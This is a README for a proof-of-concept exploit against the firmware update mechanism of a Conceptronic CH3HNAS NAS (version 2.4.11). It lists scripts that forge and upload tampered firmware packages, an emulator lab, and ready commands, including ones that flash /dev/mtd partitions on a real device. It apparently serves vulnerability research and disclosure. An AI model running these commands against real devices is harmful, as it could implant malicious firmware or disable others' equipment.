# B10-08 PoC - Conceptronic CH3HNAS (C05-328) 2.4.11

Authorised lab use only (own device or emulator). Python 3, standard library only; the lab additionally needs
`7z`, `debugfs`, `mke2fs`, `cpio`, Go and the conda env of the server.

| File | Purpose |
|---|---|
| `exploit.py` | Minimal end-to-end exploit against a chosen target: forges the package, uploads it, calls `Decompression` and (with `--stage flash`) the three `*_upgrade` steps |
| `forge.py` | Builds the PoC packages used in the report (`forged.tar`, `tampered.tar`, and with `--other-bootfs` `othermodel.tar`, `bypass.tar`) |
| `emu/build_lab.sh` | Unpacks the firmware and builds the guest initramfs (vendor user space + documented lab shims) |
| `emu/run_poc.sh` | Boots the VM once and sends all requests of the report (`emu/run_poc.py`); writes transcript, raw responses and the console log |
| `emu/*.go`, `emu/lab_*.sh` | Lab pieces: early boot/observation helper, ext2 reader, flash writer stand-in, loop-mount shim |
| `make_shots.py` | Re-renders `image/1..5.png` from the saved vendor files and the saved transcript |

## Against the emulated device (what the report shows)

```sh
bash poc/emu/build_lab.sh C05-328_CH3HNAS_Firmware_Update_v2.4.11_Funplug.zip _work/lab
bash poc/emu/run_poc.sh _work/lab _work/lab/_work/unpack/Firmware/CH3HNAS-Funplug.2.4.11.bin _work/run
python3 -I poc/make_shots.py . ../../tools/shot/shot.py      # optional
```

`run_poc.sh` forwards guest port 80 to a random `127.0.0.1` port (`restrict=on`, no other network) and prints one
line per request. Expected: `-finish-` for `Kernel/Bootfs/FileSystem_upgrade` of `forged.tar`, `error` for `tampered.tar`
and `othermodel.tar`, `-finish-` for `bypass.tar`. The upload of a ~580 KB package takes about one minute in TCG.
Delete `_work/` afterwards.

## Against a real device (not done in this job)

```sh
python3 poc/exploit.py --target http://DEVICE --vendor-tar CH3HNAS-Funplug.2.4.11.bin --stage upload   # upload + unpack only
python3 poc/exploit.py --target http://DEVICE --vendor-tar CH3HNAS-Funplug.2.4.11.bin --stage flash    # writes /dev/mtd1-3
```

`--stage reboot` additionally calls `setup.cgi?reboot`. `exploit.py` sends the same requests as `emu/run_poc.py`
and was only checked offline (package forging); it was not run against any device.
